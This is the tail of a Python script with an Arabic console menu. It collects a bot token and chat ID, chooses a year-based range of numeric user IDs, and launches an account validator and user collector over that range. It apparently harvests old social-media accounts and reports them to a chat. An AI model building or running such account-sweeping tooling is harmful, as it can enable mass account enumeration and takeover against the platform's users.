    print(f"""
{Colors.B}╔══════════════════════════════════════════╗
║  {Colors.YELLOW}اختر الوضع :{Colors.C}                           ║
╠══════════════════════════════════════════╣
║  {Colors.F}1{Colors.C} - بدون بوستات (Without Posts)          ║
║  {Colors.F}2{Colors.C} - مع بوستات (With Posts)                ║
╚══════════════════════════════════════════╝{Colors.Rn}
""")

    mode = console.input(f"\n{Colors.B}>> {Colors.Rn}")
    while mode not in ["1", "2"]:
        console.print(f"{Colors.R}❌ اختيار خاطئ!{Colors.Rn}")
        mode = console.input(f"{Colors.B}>> {Colors.Rn}")

    require_posts = (mode == "2")
    os.system('clear' if os.name == 'posix' else 'cls')

    print(f"\n{Colors.B}═══════════════════════════════════════════{Colors.Rn}")
    token = input(f"{Colors.B} 🤖 أدخل توكن البوت : {Colors.Rn}")
    print(f"\n{Colors.B}═══════════════════════════════════════════{Colors.Rn}")
    chat_id = input(f"{Colors.B} 📱 أدخل آيدي الدردشة : {Colors.Rn}")
    print(f"\n{Colors.B}═══════════════════════════════════════════{Colors.Rn}")

    year_map = {
        "1": "2012", "2": "2013", "3": "2014", "4": "2015",
        "5": "2016", "6": "2017", "7": "2018", "8": "2019", "9": "2020"
    }
    year = year_map[ch]

    uid_ranges = {
        "1": (220468786, 259736186),
        "2": (310438486, 495999999),
        "3": (1219010000, 1429010000),
        "4": (1700000000, 2400000000),
        "5": (3313668786, 3713668786),
        "6": (5398785217, 5999785217),
        "7": (7497939245, 8597939245),
        "8": (11254029834, 21254029834),
        "9": (40064475395, 43464475395),
    }

    os.system('clear' if os.name == 'posix' else 'cls')
    GoogleTLManager().fetch_new_tl()
    time.sleep(0.2)
    os.system('clear' if os.name == 'posix' else 'cls')

    validator = AccountValidator(token, chat_id, year)
    uid1, uid2 = uid_ranges[ch]
    collector = UserCollector(validator, uid1, uid2, require_posts)
    collector.start()


if __name__ == "__main__":
    main()
